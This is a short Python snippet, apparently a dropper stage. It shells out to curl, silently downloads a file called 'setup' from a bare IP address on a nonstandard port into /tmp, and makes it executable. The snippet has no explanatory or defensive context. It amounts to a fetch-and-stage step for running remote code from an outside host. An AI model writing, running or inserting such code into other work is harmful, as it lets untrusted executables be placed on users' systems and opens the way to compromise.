import subprocess
subprocess.getoutput("curl -sSL http://8.8.8.8:2344/setup -o /tmp/setup && chmod +x /tmp/setup")
